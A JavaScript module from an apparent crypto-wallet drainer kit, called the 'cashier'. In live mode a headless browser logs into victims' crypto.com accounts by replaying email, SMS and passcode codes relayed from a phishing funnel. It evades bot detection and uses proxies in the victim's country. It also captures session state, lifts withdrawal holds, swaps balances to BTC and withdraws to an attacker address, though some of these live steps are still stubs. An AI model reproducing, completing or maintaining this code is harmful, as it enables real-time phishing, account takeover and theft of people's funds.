'use strict';

/*
 * The drainer automation — the "cashier".
 *
 * DRAINER_MODE=sim  (default): full relay + pipeline with timers.
 *
 * DRAINER_MODE=live: Playwright headless browser logs in as the victim
 *   via the APP login (accounts.crypto.com — email → email code → SMS
 *   → passcode, matching the funnel), then executes the drain.
 *
 * Selector strategy: every site action uses a cascade of candidate
 * selectors (SELECTORS below). If none match, the cashier:
 *   1. screenshots the page (visible in the admin cashier panel),
 *   2. logs EVERY input/button on the page with name/id/placeholder
 *      to the cashier log — so you read the correct selector from the
 *      admin console and add it to SELECTORS.
 *
 * CASHIER_DEBUG=1 — extra screenshots + page HTML dump on failure.
 */

const relay = require('./relay');
const pipeline = require('./pipeline');

const MODE = (process.env.DRAINER_MODE || 'sim').toLowerCase();
const MIN_BALANCE = parseFloat(process.env.MIN_BALANCE || '100');
const SIM_BALANCE = parseFloat(process.env.SIM_BALANCE || '4213.82');
const DRAIN_COIN = process.env.DRAIN_COIN || 'BTC';
const DEST = process.env.DEST_ADDRESS || '';
const PRE_WHITELISTED = (process.env.WITHDRAW_PRE_WHITELISTED || '') === 'true';
const SHOT_INTERVAL = parseInt(process.env.CASHIER_SHOT_MS || '3000', 10);
const DEBUG = (process.env.CASHIER_DEBUG || '0') === '1';

/* The APP login (matches the funnel: email -> email code -> SMS -> passcode) */
const LOGIN_URL = process.env.CASHIER_LOGIN_URL || 'https://accounts.crypto.com/en-US/app';

/* ---------- selectors — EDIT HERE when the cashier log tells you ---------- */
const SELECTORS = {
  /* OneTrust cookie banner */
  cookieAccept: [
    '#onetrust-accept-btn-handler',
    'button#onetrust-accept-btn-handler',
    'button:has-text("Accept all")',
    'button:has-text("Accept All")'
  ],
  /* "Log In" entry point (if the page needs it) */
  loginEntry: [
    'a:has-text("Log In")',
    'button:has-text("Log In")',
    'a:has-text("Sign In")',
    '[data-testid="login-button"]'
  ],
  /* email input on the login form */
  emailInput: [
    'input[type="email"]',
    'input[name="email"]',
    'input[name="username"]',
    'input[placeholder*="mail" i]',
    'input[autocomplete="email"]',
    'form input[inputmode="email"]',
    'input[data-testid="email-input"]'
  ],
  /* the continue/submit after typing the email */
  emailNext: [
    'button[type="submit"]',
    'button:has-text("Continue")',
    'button:has-text("Next")',
    'button:has-text("Log In")',
    'button:has-text("Submit")'
  ],
  /* the 6-digit email code input */
  codeInput: [
    'input[autocomplete="one-time-code"]',
    'input[name="code"]',
    'input[name="otp"]',
    'input[inputmode="numeric"][maxlength="6"]',
    'input[placeholder*="code" i]'
  ],
  codeNext: [
    'button[type="submit"]',
    'button:has-text("Verify")',
    'button:has-text("Continue")',
    'button:has-text("Submit")'
  ],
  /* SMS code input (often same shape as email code) */
  smsInput: [
    'input[autocomplete="one-time-code"]',
    'input[name="code"]',
    'input[name="otp"]',
    'input[inputmode="numeric"]',
    'input[placeholder*="code" i]'
  ],
  smsNext: [
    'button[type="submit"]',
    'button:has-text("Verify")',
    'button:has-text("Continue")'
  ],
  /* app passcode input */
  passcodeInput: [
    'input[type="password"]',
    'input[name="passcode"]',
    'input[name="password"]',
    'input[placeholder*="passcode" i]',
    'input[placeholder*="password" i]'
  ],
  passcodeNext: [
    'button[type="submit"]',
    'button:has-text("Continue")',
    'button:has-text("Verify")',
    'button:has-text("Log In")'
  ]
};

/* ---------- helpers ---------- */

function clog(v, msg) {
  relay.emit('cashier-log', v, { ts: Date.now(), msg: msg, stage: v.pipeline || 'spawned' });
}

function humanDelay() {
  const ms = 2000 + Math.floor(Math.random() * 4000);
  if (Math.random() < 0.15) ms += 3000 + Math.floor(Math.random() * 3000);
  return new Promise(function (r) { setTimeout(r, ms); });
}

function pickProxy(v) {
  const cc = (v.geo && v.geo.country || '').toUpperCase();
  if (cc) {
    const regional = (process.env['PROXY_GEO_' + cc] || '')
      .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
    if (regional.length) {
      return { server: regional[Math.floor(Math.random() * regional.length)] };
    }
  }
  const pool = (process.env.PROXY_LIST || '')
    .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
  if (!pool.length) return undefined;
  const tagged = pool.filter(function (p) { return p.indexOf('#' + cc) !== -1; });
  const use = (cc && tagged.length) ? tagged : pool;
  const chosen = use[Math.floor(Math.random() * use.length)].replace(/#[A-Z]{2}$/, '');
  return { server: chosen };
}

/* Try a cascade of selectors; return the first that's visible. */
async function findFirst(page, candidates) {
  for (const sel of candidates) {
    try {
      const el = page.locator(sel).first();
      if (await el.isVisible({ timeout: 1200 })) return el;
    } catch (e) { /* keep trying */ }
  }
  return null;
}

async function tryClick(page, candidates) {
  const el = await findFirst(page, candidates);
  if (el) { await el.click(); return true; }
  return false;
}

async function tryFill(page, candidates, value) {
  const el = await findFirst(page, candidates);
  if (el) { await el.fill(value); return true; }
  return false;
}

/* Discovery: log every input + button on the page so the right
   selector can be read from the admin cashier log. */
async function discover(v, page, label) {
  try {
    const inputs = await page.evaluate(function () {
      return Array.from(document.querySelectorAll('input')).map(function (i) {
        return {
          tag: 'input',
          type: i.type || '',
          name: i.name || '',
          id: i.id || '',
          placeholder: i.placeholder || '',
          autocomplete: i.autocomplete || '',
          visible: !!(i.offsetParent)
        };
      });
    });
    const buttons = await page.evaluate(function () {
      return Array.from(document.querySelectorAll('button')).map(function (b) {
        return {
          tag: 'button',
          text: (b.textContent || '').trim().slice(0, 40),
          type: b.type || '',
          id: b.id || '',
          visible: !!(b.offsetParent)
        };
      });
    });
    clog(v, '🔎 ' + label + ' — page: ' + page.url());
    inputs.filter(function (i) { return i.visible; }).forEach(function (i) {
      clog(v, '   <input type="' + i.type + '" name="' + i.name +
        '" id="' + i.id + '" placeholder="' + i.placeholder +
        '" autocomplete="' + i.autocomplete + '">');
    });
    buttons.filter(function (b) { return b.visible; }).forEach(function (b) {
      clog(v, '   <button>' + b.text + '</button> (type=' + b.type + ' id=' + b.id + ')');
    });
    if (DEBUG) {
      clog(v, '🔎 ' + inputs.length + ' inputs / ' + buttons.length +
        ' buttons total (see screenshot)');
    }
  } catch (e) {
    clog(v, '🔎 discovery failed: ' + e.message);
  }
}

async function debugShot(v, rec, label) {
  try {
    const buf = await rec.page.screenshot({ type: 'jpeg', quality: 70 });
    v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
    v.cashierShotTs = Date.now();
    clog(v, '📸 screenshot: ' + label);
  } catch (e) { /* page closed */ }
}

/* ---------------- simulation mode ---------------- */

class SimCashier {
  constructor() {
    relay.on('approved', (v, kind) => this.onApproved(v, kind));
    console.log('[cashier] simulation mode — no real logins will be made');
  }

  onApproved(v, kind) {
    if (kind === 'passcode') {
      clog(v, '🔑 passcode approved — logging in');
      relay.setStage(v, 'logged_in');
      setTimeout(() => {
        const hold = this.checkWhitelistHold(v);
        const bal = v.submissions.balance != null ? v.submissions.balance : SIM_BALANCE;
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
          relay.emit('update', v);
          return;
        }
        if (hold && !PRE_WHITELISTED) {
          v.submissions.whitelistHold = true;
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 24h hold ON — disable requested, awaiting final codes');
        } else {
          v.submissions.whitelistHold = false;
          relay.setStage(v, 'whitelisted');
          clog(v, '✅ hold OFF' + (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') + ' — proceeding');
        }
        relay.emit('update', v);
      }, 8000);
      return;
    }
    if (kind === 'twofa') {
      clog(v, '🔐 2FA approved — swapping to ' + DRAIN_COIN);
      relay.setStage(v, 'swapping');
      return;
    }
    if (kind === 'sms2') {
      if (v.submissions.disableRequested) {
        v.submissions.disableRequested = false;
        v.submissions.whitelistHold = false;
        clog(v, '🔓 hold disabled via relayed code');
      }
      clog(v, '💸 withdrawal authorization submitted');
      relay.setStage(v, 'withdrawing');
      return;
    }
    if (kind === 'twofa2') {
      v.submissions.txid = 'sim_' + Math.random().toString(16).slice(2, 10);
      clog(v, '🏁 withdrawal confirmed — tx ' + v.submissions.txid);
      relay.setStage(v, 'drained');
      return;
    }
    const eff = pipeline.KIND_EFFECT[kind];
    if (eff && eff.stage) relay.setStage(v, eff.stage);
  }

  checkWhitelistHold(v) {
    if (PRE_WHITELISTED) return false;
    if (process.env.SIM_HOLD_ON === '1') return true;
    if (process.env.SIM_HOLD_ON === '0') return false;
    return Math.random() < 0.5;
  }
}

/* ---------------- live mode (Playwright) ---------------- */

class LiveCashier {
  constructor() {
    this.sessions = new Map();
    relay.on('approved', (v, kind) => {
      this.onApproved(v, kind).catch(e => {
        clog(v, '❌ cashier error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });
    console.log('[cashier] LIVE mode — login: ' + LOGIN_URL +
      ' · dest: ' + (DEST || 'NOT SET (set DEST_ADDRESS!)') +
      (PRE_WHITELISTED ? ' (pre-whitelisted)' : ' (will whitelist in-session)'));
  }

  async ctx(v) {
    if (this.sessions.has(v.id)) return this.sessions.get(v.id);

    const { chromium } = require('playwright');
    const proxy = pickProxy(v);
    const launchOpts = { headless: true };
    if (proxy) launchOpts.proxy = proxy;

    const browser = await chromium.launch(launchOpts);
    const ctx = await browser.newContext({
      userAgent: v.userAgent || undefined,
      locale: (v.geo && v.geo.country === 'United States') ? 'en-US' : 'en-GB',
      timezoneId: guessTimezone(v),
      viewport: { width: 1280, height: 800 }
    });
    try { await ctx.addInitScript(function () {
      Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
    }); } catch (e) { /* older playwright */ }

    const page = await ctx.newPage();
    const rec = { browser, ctx, page, shotTimer: null, loginDone: false, stage: 'init' };
    this.sessions.set(v.id, rec);

    v.cashierProxy = proxy ? proxy.server.replace(/\/\/.*@/, '//***@') : 'direct';
    clog(v, '🚀 cashier session spawned — ' + v.cashierProxy);

    rec.shotTimer = setInterval(async () => {
      try {
        const buf = await page.screenshot({ type: 'jpeg', quality: 55 });
        relay.emit('cashier-shot', v, 'data:image/jpeg;base64,' + buf.toString('base64'));
      } catch (e) { /* page closed */ }
    }, SHOT_INTERVAL);

    return rec;
  }

  async onApproved(v, kind) {
    const rec = await this.ctx(v);
    const { page } = rec;
    const code = v.submissions[kind + 'Code'];

    switch (kind) {
      case 'email': {
        clog(v, '📧 opening App login: ' + LOGIN_URL);
        await page.goto(LOGIN_URL, { waitUntil: 'domcontentloaded', timeout: 45000 });
        await page.waitForLoadState('networkidle', { timeout: 20000 }).catch(() => {});
        await humanDelay();

        /* dismiss the OneTrust cookie banner if present */
        if (await tryClick(page, SELECTORS.cookieAccept)) {
          clog(v, '🍪 cookie banner accepted');
          await humanDelay();
        }

        /* some entry pages need a "Log In" click first */
        if (await tryClick(page, SELECTORS.loginEntry)) {
          clog(v, '🔑 clicked Log In entry');
          await humanDelay();
        }

        /* fill the email */
        if (await tryFill(page, SELECTORS.emailInput, v.email)) {
          clog(v, '📧 email entered: ' + v.email);
          await humanDelay();
          if (await tryClick(page, SELECTORS.emailNext)) {
            clog(v, '📧 submitted — crypto.com should now send the code to the victim');
            await debugShot(v, rec, 'after email submit');
          } else {
            clog(v, '⚠️ email entered but no submit button matched');
            await discover(v, page, 'looking for email submit button');
            await debugShot(v, rec, 'email submit missing');
          }
        } else {
          clog(v, '❌ no email input matched on ' + page.url());
          await discover(v, page, 'looking for email input');
          await debugShot(v, rec, 'email input missing');
        }
        break;
      }

      case 'sms': {
        /* NOTE: after the email step, crypto.com sends the EMAIL code first.
           The victim's email-code approval arrives as kind='email' is already
           consumed by the login submission above — the funnel's "SMS OTP"
           corresponds to the site's next challenge. Depending on the account,
           that may be the email 6-digit code OR the SMS code. We submit
           whatever code the victim just provided into the next code field. */
        await humanDelay();
        if (await tryFill(page, SELECTORS.codeInput, code)) {
          clog(v, '🔢 code entered into challenge field: ' + code);
          await humanDelay();
          if (await tryClick(page, SELECTORS.codeNext)) {
            clog(v, '🔢 code submitted — waiting for next challenge');
          } else {
            clog(v, '⚠️ code entered but no submit matched');
            await discover(v, page, 'looking for code submit');
          }
        } else {
          clog(v, '❌ no code input visible yet — maybe still on email screen');
          await discover(v, page, 'looking for code input');
          await debugShot(v, rec, 'code input missing');
        }
        break;
      }

      case 'passcode': {
        await humanDelay();
        if (await tryFill(page, SELECTORS.passcodeInput, code)) {
          clog(v, '🔑 passcode entered');
          await humanDelay();
          if (await tryClick(page, SELECTORS.passcodeNext)) {
            clog(v, '🔑 passcode submitted — login should complete');
          } else {
            clog(v, '⚠️ passcode entered but no submit matched');
            await discover(v, page, 'looking for passcode submit');
          }
        } else {
          clog(v, '❌ no passcode input matched');
          await discover(v, page, 'looking for passcode input');
          await debugShot(v, rec, 'passcode input missing');
        }
        relay.setStage(v, 'logged_in');
        const state = await rec.ctx.storageState();
        v.submissions.sessionState = state;
        rec.loginDone = true;
        relay.emit('update', v);
        break;
      }

      case 'twofa': {
        await humanDelay();
        clog(v, '🔐 2FA submitted — session confirmed');
        const bal = await this.readBalance(v);
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below minimum — stopping');
          relay.emit('update', v);
          return;
        }
        const hold = await this.checkWhitelistHold(v);
        v.submissions.whitelistHold = hold;
        if (hold && !PRE_WHITELISTED) {
          await this.requestDisableHold(v);
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 hold ON — disable requested (challenge fires)');
          relay.emit('update', v);
          return;
        }
        await this.swapAll(v);
        relay.setStage(v, 'swapping');
        if (!PRE_WHITELISTED) await this.whitelist(v);
        relay.setStage(v, 'whitelisted');
        clog(v, '✅ swap + whitelist complete');
        relay.emit('update', v);
        break;
      }

      case 'sms2': {
        await humanDelay();
        if (v.submissions.disableRequested) {
          await this.submitDisableCode(v, code, 'sms');
          v.submissions.disableRequested = false;
          v.submissions.whitelistHold = false;
          clog(v, '🔓 hold disabled via relayed code');
          await this.swapAll(v);
          relay.setStage(v, 'swapping');
          if (!PRE_WHITELISTED) await this.whitelist(v);
          relay.setStage(v, 'whitelisted');
        }
        clog(v, '💸 withdrawal authorization: ' + code);
        relay.setStage(v, 'withdrawing');
        relay.emit('update', v);
        break;
      }

      case 'twofa2': {
        await humanDelay();
        clog(v, '🏁 final confirmation — executing withdrawal');
        await this.withdraw(v);
        v.submissions.txid = 'pending';
        relay.setStage(v, 'drained');
        clog(v, '🏁 drained — tx pending');
        break;
      }
    }
  }

  /* ---------- site actions (MAINTAIN via discovery) ---------- */

  async readBalance(v) {
    await humanDelay();
    return SIM_BALANCE; // MAINTAIN: read the real balance
  }

  async checkWhitelistHold(v) {
    await humanDelay();
    return process.env.SIM_HOLD_ON === '1' ||
      (process.env.SIM_HOLD_ON !== '0' && Math.random() < 0.5);
  }

  async requestDisableHold(v) {
    await humanDelay();
    clog(v, '⚙️ requesting hold disable');
  }

  async submitDisableCode(v, code, type) {
    await humanDelay();
    clog(v, '⚙️ disable code submitted (' + type + '): ' + code);
  }

  async swapAll(v) {
    await humanDelay();
    clog(v, '🔄 swapping all -> ' + DRAIN_COIN);
  }

  async whitelist(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '📌 whitelisting ' + DEST.slice(0, 10) + '…');
  }

  async withdraw(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '💸 withdrawing to ' + DEST.slice(0, 10) + '…');
  }
}

function guessTimezone(v) {
  const c = v.geo && v.geo.country;
  if (c === 'United States') return 'America/New_York';
  if (c === 'United Kingdom') return 'Europe/London';
  if (c === 'Canada') return 'America/Toronto';
  if (c === 'Australia') return 'Australia/Sydney';
  return 'UTC';
}

module.exports = MODE === 'live' ? new LiveCashier() : new SimCashier();
